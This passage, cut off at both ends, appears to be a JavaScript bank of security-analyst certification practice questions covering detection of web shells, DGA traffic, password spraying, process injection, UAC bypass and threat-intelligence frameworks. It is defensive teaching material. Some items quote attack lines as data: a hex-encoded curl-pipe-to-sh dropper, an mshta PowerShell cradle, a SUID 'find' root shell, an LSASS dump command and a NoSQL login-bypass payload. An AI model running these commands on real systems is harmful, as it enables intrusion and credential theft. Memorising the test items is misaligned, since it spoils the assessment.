      'genuine Chrome browsers produce Chromium BoringSSL JA3/JA4 fingerprints rather than Python OpenSSL fingerprints.',
      'PFS negotiates ephemeral Diffie-Hellman keys without turning a browser\'s ClientHello into `python-requests`.',
      'TCP checksum offload operates at Layer 4 and never alters TLS ClientHello cipher lists or HTTP headers.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'An endpoint sensor alerts that `w3wp.exe` (IIS worker process) spawned `cmd.exe /c whoami && ipconfig /all && net group "Domain Admins" /dom`. What attack has most likely occurred on this Windows web server?',
    answer: 'Web shell execution or remote code execution via a vulnerable web app.',
    distractors: [
      'Scheduled IIS log rotation triggered by Windows Task Scheduler.',
      'Authorized Let\'s Encrypt ACME TLS certificate renewal.',
      'Standard ASP.NET dynamic view compilation during app-pool recycle.',
    ],
    rationale: 'IIS worker processes (`w3wp.exe`) or Apache/Tomcat (`httpd`/`java`) spawning interactive command shells (`cmd.exe`, `powershell.exe`, `/bin/sh`) running situational-awareness reconnaissance commands is the classic signature of an active web shell or RCE exploit.',
    wrongReasons: [
      'IIS log rotation handles `.log` files internally without invoking `cmd.exe` or querying `Domain Admins`.',
      'ACME certificate clients negotiate HTTP-01/DNS-01 challenges without running `whoami` reconnaissance.',
      'ASP.NET compilation invokes `csc.exe`/`vbc.exe` compilers rather than `net group "Domain Admins"` shell commands.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A workstation generates `1,400` DNS `NXDOMAIN` responses in three minutes for domains like `xk92mva7qpl0.biz`, `q81nvb4ztr99.org`, and `m47plx9wqa12.net`. Which malware mechanism explains this spike?',
    answer: 'A Domain Generation Algorithm (DGA) hunting for an active C2 rendezvous domain.',
    distractors: [
      'Misconfigured internal split-horizon reverse PTR zone transfers.',
      'Browser DNS prefetching on a corporate SharePoint intranet page.',
      'Normal mDNS (`UDP 5353`) printer discovery on the local subnet.',
    ],
    rationale: 'Malware using a Domain Generation Algorithm (DGA) computes hundreds of pseudo-random high-entropy domains from a date/seed; nearly all return `NXDOMAIN` until the implant hits the one domain registered by the operator.',
    wrongReasons: [
      'reverse PTR lookups query `.in-addr.arpa` IP namespaces rather than high-entropy `.biz/.org/.net` domains.',
      'intranet SharePoint prefetching resolves valid corporate hostnames rather than 1,400 random NXDOMAINs.',
      'local mDNS runs multicast on `.local` over UDP 5353 rather than recursive external TLD queries.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Firewall NetFlow logs show a single external IP sending TCP `SYN` packets to port `445` across all `254` host addresses in `10.20.30.0/24` within four seconds, receiving `RST` from 250 hosts. How is this reconnaissance classified?',
    answer: 'A horizontal TCP port sweep targeting SMB (`445/tcp`) across a subnet.',
    distractors: [
      'A vertical full-port scan enumerating 65,535 ports on a single server.',
      'An ICMP Smurf broadcast amplification denial-of-service attack.',
      'Passive ARP cache listening on a mirrored switch SPAN interface.',
    ],
    rationale: 'Probing the *same* single destination port (`445/tcp`) across *many* target IP addresses is a horizontal scan (port sweep), whereas probing many ports on one target IP is a vertical scan.',
    wrongReasons: [
      'vertical scans probe hundreds or thousands of distinct ports on one target host rather than one port across 254 hosts.',
      'Smurf attacks spoof ICMP Echo Requests to broadcast addresses rather than sending TCP SYN probes to port 445.',
      'passive listening transmits zero packets and never generates inbound SYN or outbound RST flows.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'An analyst decodes a suspicious hex-encoded string `63 75 72 6c 20 2d 73 20 68 74 74 70 3a 2f 2f 31 39 38 2e 35 31 2e 31 30 30 2e 39 2f 73 2e 73 68 20 7c 20 73 68` found inside a Linux cron job. What action does this payload perform?',
    answer: 'Silently fetches `http://198.51.100.9/s.sh` via `curl -s` and pipes it into `sh`.',
    distractors: [
      'Rotates `/var/log/syslog` archives using `gzip -9` every midnight.',
      'Updates Ubuntu APT repository GPG keys over HTTPS port 443.',
      'Mounts an encrypted NFSv4 backup volume from `198.51.100.9`.',
    ],
    rationale: 'Converting the ASCII hex bytes decodes directly to `curl -s http://198.51.100.9/s.sh | sh`, a classic Linux dropper persistence one-liner executing remote shell scripts without touching disk.',
    wrongReasons: [
      'none of the decoded ASCII bytes invoke `logrotate` or `gzip` archive utilities.',
      '`apt-key` / `gpg` over HTTPS is absent; the command pipes unencrypted HTTP directly into `/bin/sh`.',
      'no `mount -t nfs4` syntax is present in the decoded string.',
    ],
    verify: () => Buffer.from('6375726c202d7320687474703a2f2f3139382e35312e3130302e392f732e7368207c207368', 'hex').toString('utf8') === 'curl -s http://198.51.100.9/s.sh | sh',
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'EDR flags `mshta.exe` launching with command line `mshta.exe vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -ep bypass..."":close")` on a receptionist PC. Why do attackers favor `mshta.exe` here?',
    answer: 'It is a signed Windows binary capable of executing inline VBScript/JScript payloads.',
    distractors: [
      'It installs kernel-mode rootkit drivers without requiring Administrator rights.',
      'It disables Windows Defender Tamper Protection via UEFI variables.',
      'It encrypts SMBv3 traffic between domain controllers automatically.',
    ],
    rationale: '`mshta.exe` (Microsoft HTML Application Host, ATT&CK `T1218.005`) is a trusted Microsoft-signed binary that executes `.hta` files or inline `vbscript:`/`javascript:` COM cradles to proxy malicious PowerShell execution.',
    wrongReasons: [
      'user-mode `mshta.exe` runs at the caller\'s privilege level and cannot load unsigned kernel drivers unprivileged.',
      'Defender Tamper Protection resists user-mode command-line changes and is unrelated to HTML Application Host.',
      'SMBv3 encryption is handled by `srv2.sys`/`mrxsmb.sys` kernel drivers rather than `mshta.exe`.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Database server monitoring alerts at `03:15Z` that CPU hit `99%` sustained across all cores while outbound Stratum TCP connections opened to `pool.supportxmr` on port `3333`. Which threat has compromised the server?',
    answer: 'Unauthorized cryptojacking (cryptocurrency mining) malware.',
    distractors: [
      'A double-extortion ransomware wiper encrypting NTFS MFT records.',
      'An ARP cache poisoning Man-in-the-Middle sniffer on VLAN 10.',
      'Passive credential harvesting reading cleartext FTP banners.',
    ],
    rationale: 'Sustained ~100% CPU/GPU utilization paired with outbound Stratum mining-pool connections (`TCP 3333/4444/14444`, e.g., XMRig Monero pools) is the textbook signature of cryptojacking (`T1496`).',
    wrongReasons: [
      'ransomware spikes disk I/O briefly while renaming files and drops ransom notes rather than maintaining Stratum pool sessions.',
      'passive MITM ARP sniffing consumes negligible CPU and does not connect to external mining pools.',
      'cleartext banner sniffing is near-zero CPU and unrelated to Stratum port 3333.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Authentication logs on an internet-facing VPN portal show `1,850` distinct usernames tested with the single password `Autumn2026!` from `40` residential proxy IPs at one attempt per account every 45 minutes. Which attack pattern is this?',
    answer: 'Low-and-slow distributed password spraying avoiding per-account lockouts.',
    distractors: [
      'Single-account high-velocity brute-force dictionary exhaustion.',
      'Kerberos Golden Ticket forgery using a compromised `krbtgt` hash.',
      'Session fixation exploiting predictable URL query session IDs.',
    ],
    rationale: 'Testing one common seasonal password (`Autumn2026!`) across thousands of accounts slowly across rotating proxy IPs is **password spraying** (`T1110.003`), engineered specifically to stay beneath per-user lockout thresholds (e.g., 5 bad tries in 30 minutes).',
    wrongReasons: [
      'traditional brute-force hammers thousands of passwords against one username, immediately tripping account lockout.',
      'Golden Tickets forge offline Kerberos TGTs post-compromise without generating failed VPN password attempts.',
      'session fixation pre-sets a session cookie ID rather than submitting credentials across 1,850 accounts.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A malware analyst computes Shannon byte entropy across four executables in `C:\\Temp`: `report_tool.exe` (`5.12 bits/byte`), `sync_helper.exe` (`7.94 bits/byte`), `cli_parse.exe` (`5.45 bits/byte`), and `log_view.exe` (`4.88 bits/byte`). Why does `sync_helper.exe` warrant priority unpacking/memory analysis?',
    answer: 'Entropy near `8.0 bits/byte` strongly indicates packed or encrypted payload sections.',
    distractors: [
      'Entropy above `7.5 bits/byte` proves the binary is plain ASCII text.',
      'Standard compiled C# binaries always measure exactly `8.00 bits/byte`.',
      'High byte entropy confirms valid Microsoft Authenticode EV signing.',
    ],
    rationale: 'Byte Shannon entropy ranges from `0.0` (uniform bytes) to `8.0 bits/byte` (completely random uniform distribution); normal native/managed executables average `4.8–6.3`, whereas `7.94` signals compressed/packed (UPX/custom) or AES/XOR-encrypted malware stubs.',
    wrongReasons: [
      'plain English ASCII text typically exhibits low entropy around `4.0–4.8 bits/byte`, nowhere near `7.94`.',
      'unpacked .NET/C# IL binaries contain structured metadata tables and strings averaging `5.0–5.8 bits/byte`.',
      'Authenticode signatures append an ASN.1 PKCS#7 certificate block without raising whole-binary entropy to `7.94`.',
    ],
    verify: () => 7.94 <= 8.0 && 7.94 > 7.2,
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Sysmon Event ID 8 (`CreateRemoteThread`) fires when `rundll32.exe` allocates memory inside `explorer.exe` and starts execution at an unbacked RWX address. Which adversary evasion technique is occurring?',
    answer: 'Process injection (`T1055`) hiding malicious code inside a trusted process.',
    distractors: [
      'DLL search-order hijacking via a writable `PATH` directory on disk.',
      'UEFI Secure Boot shim downgrade via physical USB boot media.',
      'ARP spoofing between the default gateway and local workstation.',
    ],
    rationale: '`VirtualAllocEx` + `WriteProcessMemory` + `CreateRemoteThread` (logged by Sysmon Event ID 8) injects shellcode or a reflective DLL directly into a legitimate running process (`explorer.exe`) to masquerade under its token and network profile.',
    wrongReasons: [
      'DLL search-order hijacking loads a rogue `.dll` file from disk during process startup rather than calling `CreateRemoteThread` into RWX RAM.',
      'UEFI bootkit shims execute pre-OS firmware code rather than userland `rundll32 -> explorer` remote threads.',
      'ARP spoofing is a Layer 2 network attack unrelated to host `CreateRemoteThread` API calls.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'NetFlow monitoring shows an internal research workstation that normally uploads `15 MB/day` suddenly transferring `42 GB` over TCP port `443` to a consumer cloud-storage IP between `01:30Z` and `02:15Z`. Which indicator category is this?',
    answer: 'Volumetric behavioral anomaly indicating potential data exfiltration.',
    distractors: [
      'Standard NTP stratum clock drift polling (`UDP 123`).',
      'Known atomic file-hash IOC match at rest on disk.',
      'Inbound SYN flood denial-of-service saturating ingress bandwidth.',
    ],
    rationale: 'A `2,800x` off-hours outbound upload spike (`42 GB` vs `15 MB` baseline) over HTTPS to consumer storage (`T1567.002`) is a classic behavioral/volumetric network anomaly signaling staging and exfiltration.',
    wrongReasons: [
      'NTP exchanges tiny 48-byte UDP packets on port 123 rather than 42 GB TCP 443 uploads.',
      'network byte-transfer deviations represent behavioral telemetry rather than static file SHA-256 hashes.',
      'inbound SYN floods send tiny inbound TCP headers rather than 42 GB of outbound egress payload.',
    ],
    verify: () => (42 * 1000) / 15 === 2800,
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'On a Linux production web host, `auditd` logs `chmod u+s /usr/bin/find` executed shortly after an Apache exploit. Why is setting the SUID bit on `/usr/bin/find` a critical persistence finding?',
    answer: 'Any unprivileged local user can invoke `find -exec /bin/sh -p` to gain root.',
    distractors: [
      'It disables Linux ASLR memory randomization across all running containers.',
      'It opens TCP port 23 for unauthenticated external Telnet connections.',
      'It prevents `rsyslog` from writing authentication failures to disk.',
    ],
    rationale: 'An SUID-root binary executes with effective UID `0` (`root`); abusing GTFOBins like `find . -exec /bin/sh -p \\;` gives an attacker instant local privilege escalation persistence whenever their unprivileged shell returns.',
    wrongReasons: [
      'kernel ASLR is controlled via `/proc/sys/kernel/randomize_va_space`, not file SUID bits.',
      'file permission bits on `find` do not install or start network `telnetd` listeners.',
      '`rsyslog` daemon logging continues unaffected by SUID bits on `/usr/bin/find`.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A Windows Registry monitor alerts on a new value under `HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\Command` pointing to `C:\\Users\\dev\\AppData\\Local\\Temp\\upd.exe` with an empty `DelegateExecute` string, followed by `fodhelper.exe`. What did the attacker achieve?',
    answer: 'User Account Control (UAC) bypass executing `upd.exe` at High Integrity.',
    distractors: [
      'Domain-wide Active Directory schema replication to backup controllers.',
      'Kernel PatchGuard disablement on 64-bit Windows 11 Enterprise.',
      'Automatic SMBv1 downgrade across remote print servers.',
    ],
    rationale: 'Auto-elevating Windows binaries like `fodhelper.exe` and `eventvwr.exe` look up `HKCU\\Software\\Classes\\ms-settings` before `HKLM`; hijacking that user-writable key (`T1548.002`) silently launches `upd.exe` in a High-Integrity admin token without a UAC prompt.',
    wrongReasons: [
      '`HKCU` is a local per-user registry hive and never triggers Active Directory schema replication.',
      'Kernel PatchGuard (KPP) runs in ring 0 and is unaffected by user-mode UAC auto-elevation bypasses.',
      'SMBv1 protocol state is governed by `LanmanServer` / Windows Features rather than `ms-settings` shell keys.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Web application logs show 400 rapid POST requests to `/api/login` containing JSON body `{"username": {"$ne": null}, "password": {"$ne": null}}`, one of which returned an admin JWT. Which injection class succeeded?',
    answer: 'NoSQL operator injection bypassing authentication predicates.',
    distractors: [
      'Classic XML External Entity (`XXE`) DTD file disclosure.',
      'Time-based blind PostgreSQL `pg_sleep()` SQL injection.',
      'LDAP wildcard attribute enumeration against port 389.',
    ],
    rationale: 'Passing MongoDB/NoSQL query operators like `{"$ne": null}` ("not equal to null") in unvalidated JSON bodies evaluates to true for the first matching document (often admin), bypassing login checks without SQL syntax.',
    wrongReasons: [
      'XXE requires an XML parser processing `<!ENTITY ... SYSTEM "file://...">` declarations rather than JSON `$ne` operators.',
      'relational SQL databases do not evaluate MongoDB JSON `$ne` query object operators.',
      'LDAP injection uses filter characters like `*)(uid=*))(|(uid=*` rather than JSON `$ne` objects.',
    ],
  },

  // ================= CYSA1.3 (20 items) =================
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'According to David Bianco\'s Pyramid of Pain, rank the following four indicator types from EASIEST for an adversary to change (bottom) to HARDEST for an adversary to change (top).',
    answer: 'Hash Values -> IP Addresses -> Domain Names -> TTPs.',
    distractors: [
      'TTPs -> Domain Names -> IP Addresses -> Hash Values.',
      'IP Addresses -> Hash Values -> TTPs -> Domain Names.',
      'Domain Names -> Hash Values -> IP Addresses -> TTPs.',
    ],
    rationale: 'Re-padding a binary changes its SHA-256 hash in seconds (trivial), rotating proxy IPs is easy, registering new domains takes minor effort (simple), whereas changing behavioral TTPs at the apex forces attackers to re-architect their tradecraft.',
    wrongReasons: [
      'placing TTPs at the bottom inverts the entire Pyramid of Pain from toughest to most trivial.',
      'swapping hashes above IPs and TTPs below domains contradicts the six-tier Pyramid ordering.',
      'domains require registrar/DNS setup and sit above both hashes and raw IP addresses.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'What are the four core linked vertices of the Diamond Model of Intrusion Analysis?',
    answer: 'Adversary, Capability, Infrastructure, and Victim.',
    distractors: [
      'Preparation, Detection, Containment, and Eradication.',
      'Confidentiality, Integrity, Availability, and Non-Repudiation.',
      'Reconnaissance, Delivery, Exploitation, and Exfiltration.',
    ],
    rationale: 'The Diamond Model structures every intrusion event around four connected nodes—Adversary, Capability (malware/exploits), Infrastructure (IPs/domains/C2), and Victim—allowing analysts to pivot analytically across campaigns.',
    wrongReasons: [
      'Preparation through Eradication describe the NIST SP 800-61 incident response lifecycle phases.',
      'Confidentiality, Integrity, and Availability form the classic CIA security triad rather than Diamond vertices.',
      'Reconnaissance, Delivery, Exploitation, and Exfiltration are stages of the Lockheed Martin Cyber Kill Chain.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'An ISAC threat feed delivers structured JSON threat-intelligence bundles over an HTTPS collection server so the SOC\'s Threat Intelligence Platform (TIP) ingests IOCs and ATT&CK mappings automatically. Which standard pair powers the data schema and HTTPS transport?',
    answer: 'STIX 2.1 for JSON representation and TAXII 2.1 for HTTPS transport.',
    distractors: [
      'SCAP for vulnerability scoring and OVAL for transport.',
      'SAML 2.0 for indicator representation and RADIUS for transport.',
      'YARA for JSON serialization and NetFlow v9 for transport.',
    ],
    rationale: 'Structured Threat Information Expression (STIX 2.x) defines the JSON graph schema for indicators, threat actors, and TTPs, while Trusted Automated Exchange of Intelligence Information (TAXII 2.x) provides the RESTful HTTPS transport API.',
    wrongReasons: [
      'SCAP and OVAL audit local endpoint configuration/patch compliance rather than transporting CTI feeds.',
      'SAML and RADIUS handle federated SSO and network AAA authentication rather than threat-intelligence sharing.',
      'YARA matches malware byte patterns and NetFlow exports router 5-tuples rather than serializing CTI JSON.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A threat hunter reads a CISA advisory noting an APT abuses `wmiprvse.exe` spawning `powershell.exe` to move laterally across financial networks, then queries 30 days of Sysmon Event ID 1 logs despite zero fired SIEM alerts. What makes this activity proactive threat hunting?',
    answer: 'Testing a falsifiable TTP-based hypothesis assuming stealthy breach.',
    distractors: [
      'Triaging an existing Tier-1 SIEM alert queue within the 15-minute MTTA.',
      'Running an automated monthly Nessus credentialed patch scan.',
      'Blocking known spam sender IPs at the perimeter mail gateway.',
    ],
    rationale: 'Hypothesis-driven threat hunting starts from an assumed-breach mindset, translates intelligence (such as MITRE ATT&CK `T1047` WMI execution) into a testable telemetry hypothesis, and hunts historical/live data to uncover silent dwell time—converting discoveries into new detections.',
    wrongReasons: [
      'working pre-fired SIEM tickets is reactive alert triage rather than proactive hypothesis-driven hunting.',
      'credentialed vulnerability scanning inventories missing OS patches rather than hunting live adversary tradecraft.',
      'static IP blocklisting at the mail perimeter is automated preventive filtering rather than threat hunting.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'In MITRE ATT&CK Enterprise, an attacker runs `procdump64.exe -accepteula -ma lsass.exe lsass.dmp` to extract NTLM hashes and Kerberos tickets from memory. Under which ATT&CK Tactic and Technique does this fall?',
    answer: 'Credential Access — OS Credential Dumping: LSASS Memory (`T1003.001`).',
    distractors: [
      'Initial Access — Phishing: Spearphishing Attachment (`T1566.001`).',
      'Impact — Data Encrypted for Impact (`T1486`).',
      'Resource Development — Acquire Infrastructure: Domains (`T1583.001`).',
    ],
    rationale: 'Dumping `lsass.exe` process memory—whether via Sysinternals `ProcDump`, `comsvcs.dll MiniDump`, or Mimikatz—harvests cleartext/hashed credentials and maps directly to `Credential Access -> T1003.001`.',
    wrongReasons: [
      'Spearphishing Attachment (`T1566.001`) describes initial email delivery rather than post-exploitation LSASS dumping.',
      '`T1486` covers ransomware file encryption rather than harvesting credentials from Windows memory.',
      '`T1583.001` occurs pre-compromise outside the enterprise network when attackers register C2 domains.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A CISO asks for a quarterly Threat Landscape briefing explaining geopolitical motivations of state-aligned groups targeting semiconductor IP so the Board can weight R&D investments, while Tier-2 SOC engineers ask for current C2 SHA-256 and JA3 indicators. Which intelligence tiers match each audience?',
    answer: 'Strategic intelligence for the Board; Tactical/Technical intelligence for SOC engineers.',
    distractors: [
      'Technical IOC feeds for the Board; Strategic whitepapers for firewall ACLs.',
      'Operational raw PCAPs for the Board; Financial SEC filings for YARA rules.',
      'Identical unedited STIX JSON bundles delivered verbatim to both audiences.',
    ],
    rationale: 'Strategic CTI covers high-level actor motives, industry targeting trends, and business risk for executives; Operational CTI covers specific incoming campaign timing/methods for IR leads; Tactical (TTPs) and Technical (short-lived IOCs like IPs/hashes) feed SOC engineers and controls.',
    wrongReasons: [
      'executives cannot allocate R&D risk budgets from SHA-256 digests, and firewalls cannot ingest prose whitepapers.',
      'raw packet captures overwhelm Board members while financial filings lack binary byte signatures for YARA.',
      'dumping raw machine-readable STIX JSON onto Board slides fails audience-appropriate intelligence dissemination.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'During OSINT external footprinting of its own domain (`acme-corp.example`), a defensive analyst queries public Certificate Transparency (CT) logs (`crt.sh`). Which shadow-IT exposure can CT logs reveal passively without touching company servers?',
    answer: 'Newly provisioned TLS subdomains such as `staging-jira.acme-corp.example`.',
    distractors: [
      'Local Windows SAM password hashes stored on domain laptops.',
      'Private RFC 1918 VLAN trunk tags configured on internal switches.',
      'Unpublished source-code commits inside air-gapped Git servers.',
    ],
    rationale: 'Public Certificate Authorities append every issued X.509 TLS certificate to public Certificate Transparency logs, exposing forgotten or developer-spun subdomains (`staging-jira`, `dev-api`) passively before attackers find them.',
    wrongReasons: [
      'CT logs record public X.509 certificate subject/SAN names and never contain endpoint password hashes.',
      'internal IEEE 802.1Q VLAN numbers are Layer 2 switch configs invisible to public PKI logs.',
      'air-gapped Git commits never request public CA certificates and do not appear in CT logs.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A SOC deploys an isolated, heavily instrumented decoy file server (`\\\\10.10.50.99\\Exec_M&A_2026`) containing synthetic canary credentials that zero legitimate employees or backup jobs ever access. What makes this deception control ultra-high fidelity?',
    answer: 'Any SMB touch or canary token use has a near-zero false-positive rate.',
    distractors: [
      'It replaces the need for endpoint patching across production servers.',
      'It legally authorizes offensive hack-back attacks against external IPs.',
      'It compresses SIEM storage across the entire Active Directory forest.',
    ],
    rationale: 'Internal honeypots and honeytokens/canary files have zero authorized business traffic, meaning a single `4624` logon or file-read alert against `Exec_M&A_2026` immediately signals human/automated lateral reconnaissance with minimal alert noise.',
    wrongReasons: [
      'deception detects lateral intruders rapidly but never substitutes for patching real production vulnerabilities.',
      'deploying internal honeypots is strictly defensive and never grants legal authority for external hack-back.',
      'honeypots generate low-volume high-signal alerts without compressing enterprise SIEM indices.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'An ISAC intelligence bulletin carries a Traffic Light Protocol marking of **`TLP:AMBER+STRICT`**. With whom is the recipient SOC analyst permitted to share this bulletin?',
    answer: 'Strictly within the recipient\'s own organization on a need-to-know basis.',
    distractors: [
      'Publicly on LinkedIn and external cybersecurity blogs (`TLP:CLEAR`).',
      'Across all external peer companies in the regional chamber of commerce.',
      'With third-party SaaS marketing vendors unrelated to incident response.',
    ],
    rationale: 'Under FIRST Traffic Light Protocol v2.0, `TLP:AMBER` restricts sharing to the recipient organization and its clients needing to act, while `TLP:AMBER+STRICT` tightens restriction **exclusively to the recipient\'s own organization** (no external clients or public posting).',
    wrongReasons: [
      'public internet sharing is allowed only under `TLP:CLEAR` (formerly `TLP:WHITE`).',
      'community-wide peer sharing corresponds to `TLP:GREEN`, whereas `AMBER+STRICT` forbids external redistribution.',
      'sharing restricted intelligence with unrelated marketing vendors violates `TLP:AMBER+STRICT` handling rules.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'Using the Diamond Model, an analyst observes an unknown intrusion targeting their biotech firm (`Victim`) using a custom Cobalt Strike malleable profile (`Capability`) talking to `198.51.100.210`. Pivoting on passive DNS shows `198.51.100.210` (`Infrastructure`) also resolved a domain attributed last week to `APT-BioWolf` (`Adversary`). What analytic technique was used?',
    answer: 'Infrastructure-centered pivoting across Diamond Model vertices to link campaigns.',
    distractors: [
      'Single-factor CVSS v3.1 environmental score recalculation.',
      'Static code SAST taint analysis on internal Java microservices.',
      'Quantitative SLE/ALE asset depreciation accounting.',
    ],
    rationale: 'When `Victim`, `Capability`, and `Infrastructure` are known, pivoting across shared passive-DNS/TLS `Infrastructure` artifacts links the new intrusion event to a previously tracked `Adversary` cluster in the Diamond Model.',
    wrongReasons: [
      'CVSS vector scoring rates software vulnerability severity rather than attributing adversary infrastructure.',
      'SAST inspects proprietary source code for bugs rather than pivoting across external DNS infrastructure.',
      'SLE/ALE risk formulas calculate expected dollar loss rather than clustering threat-actor campaigns.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'In the Cyber Threat Intelligence (CTI) lifecycle, which phase MUST occur BEFORE raw logs and dark-web feeds are collected so analysts do not drown in irrelevant data?',
    answer: 'Planning and Direction (defining Priority Intelligence Requirements / PIRs).',
    distractors: [
      'Dissemination and Stakeholder Feedback.',
      'Automated SOAR Firewall Blocklist Enforcement.',
      'Archival Purge and Magnetic Decommissioning.',
    ],
    rationale: 'The six-phase CTI lifecycle (`Planning & Direction -> Collection -> Processing -> Analysis -> Dissemination -> Feedback`) always starts by defining stakeholder Priority Intelligence Requirements (PIRs) to focus collection on relevant threats.',
    wrongReasons: [
      'Dissemination and Feedback occur at the end of the CTI cycle after analysis produces finished intelligence.',
      'SOAR blocklisting is a tactical consumption step downstream of collection, processing, and validation.',
      'media sanitization is unrelated to scoping intelligence requirements.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Two PE binaries dropped six months apart have completely different SHA-256 hashes because the attacker changed strings, yet both exhibit the exact same `IMPHASH` (`f34d5f2d4577ed6d9ceec516c1f5a744`). What does matching `IMPHASH` indicate?',
    answer: 'Both binaries import the exact same Windows DLL functions in the same order.',
    distractors: [
      'Both binaries were signed by the same hardware Extended Validation HSM.',
      'Both binaries communicate exclusively with the same IPv6 C2 address.',
      'Both binaries have identical byte lengths and identical compilation timestamps.',
    ],
    rationale: 'Import Hashing (`IMPHASH`) computes an MD5 over the normalized Import Address Table (library names and imported API functions in order), clustering recompiled malware variants built from the same source codebase despite changed SHA-256 digests.',
    wrongReasons: [
      'Authenticode certificates live in the PE security directory rather than the Import Address Table.',
      'hardcoded or DGA C2 strings can change freely without altering imported Win32 API ordering.',
      'adding padding or changing strings alters file size, timestamp, and SHA-256 while leaving `IMPHASH` intact.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'An analyst investigating an intrusion quickly attributes it to a famous nation-state group because one PowerShell flag matched a blog post she read that morning, ignoring three contradictory Latin-American e-crime artifacts in the logs. Which cognitive bias distorted her analysis, and which structured technique counters it?',
    answer: 'Confirmation / availability bias; counter with Analysis of Competing Hypotheses (ACH).',
    distractors: [
      'Survivorship bias; counter by disabling non-matching SIEM log sources.',
      'Sunk-cost fallacy; counter by publishing attribution publicly within ten minutes.',
      'Automation complacency; counter by deleting contradictory forensic artifacts.',
    ],
    rationale: 'Latching onto a recently read hypothesis while discounting disconfirming evidence combines availability and confirmation bias; Richards Heuer\'s **Analysis of Competing Hypotheses (ACH)** lists all plausible actor hypotheses in a matrix and systematically evaluates *disconfirming* evidence.',
    wrongReasons: [
      'turning off SIEM sources hides disconfirming evidence and worsens analytical blind spots.',
      'rushing public attribution is reckless and amplifies misattribution errors (including false-flag lures).',
      'destroying contradictory evidence violates forensic integrity and guarantees biased conclusions.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Which open-source Threat Intelligence Platform (TIP) widely used by CSISACs and SOCs stores structured event attributes, galaxies, ATT&CK tags, and Sightings for collaborative IOC/TTP sharing?',
    answer: 'MISP (Malware Information Sharing Platform).',
    distractors: [
      'Wireshark interactive packet analyzer.',
      'Hashcat GPU password recovery utility.',
      'Memtest86 physical DRAM diagnostic tool.',
    ],
    rationale: 'MISP is an open-source Threat Intelligence and Sharing Platform purpose-built to store, correlate, tag (TLP, ATT&CK galaxies), and exchange structured indicators and sightings across partner SOCs and SIEMs.',
    wrongReasons: [
      'Wireshark dissects network packet captures interactively rather than managing multi-org CTI feeds.',
      'Hashcat cracks password hashes rather than cataloging threat-intelligence events and ATT&CK galaxies.',
      'Memtest86 tests physical RAM modules for hardware bit flips.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A threat hunter baselines scheduled tasks across `2,000` workstations using frequency stacking (`least-frequent parent/command paths`). Why is frequency stacking (`long-tail analysis`) effective for persistence hunting?',
